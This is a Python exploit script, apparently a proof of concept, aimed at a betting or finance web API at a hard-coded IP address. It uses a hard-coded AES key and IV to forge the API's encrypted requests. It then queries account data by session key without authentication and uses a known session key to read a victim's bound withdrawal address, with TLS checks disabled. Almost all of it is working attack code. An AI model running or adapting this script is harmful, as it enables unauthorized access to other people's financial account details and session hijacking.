# -*- coding: utf-8 -*-
import json,base64,hashlib,requests
from Crypto.Cipher import AES
IV=b"5421698523412578"; K="46233ef7d5e864a0"
def md5(s): return hashlib.md5(s.encode()).hexdigest()
def enc(o,key):
    d=json.dumps(o,separators=(',',':')).encode(); p=16-len(d)%16; d+=bytes([p])*p
    return base64.b64encode(AES.new(key.encode(),AES.MODE_CBC,IV).encrypt(d)).decode()
def dec(t,key):
    try:
        raw=base64.b64decode(t.strip()+'='*((4-len(t.strip())%4)%4))
        if len(raw)%16: return None
        pt=AES.new(key.encode(),AES.MODE_CBC,IV).decrypt(raw)
        if 1<=pt[-1]<=16 and pt[-pt[-1]:]==bytes([pt[-1]])*pt[-1]: pt=pt[:-pt[-1]]
        return pt.rstrip(b"\x00").decode('utf-8','replace')
    except Exception: return None
S=requests.Session(); S.trust_env=False
# 1) 匿名查询任意已知 SK
dom="https://153.43.199.140"; sc="101"; cur="USDT"
h={"siteCode":sc,"currency":cur,"x-version":"9","x-data-mode":"chipher","Content-Type":"text/plain",
   "devicetype":"3","platformType":"5","language":"en-US"}
r=S.post(dom+"/hall/api/member/listAccount",headers=h,data=enc({"sessionKey":["<SESSION_KEY>"]},K),verify=False,timeout=15)
print(r.status_code, dec(r.text,K))
# 2) SK 即会话：读该账号已绑收款地址
sk="<SESSION_KEY>"; uid="<USERNAME>"
h2=dict(h); h2["token"]=sk; h2["x-object-id"]=json.dumps({"uid":uid},separators=(',',':'))
key2=md5(sk+uid)[:16]
r2=S.post(dom+"/hall/api/finance/certify/withdrawAccountInfo",headers=h2,data=enc({},key2),verify=False,timeout=15)
print(r2.status_code, dec(r2.text,key2))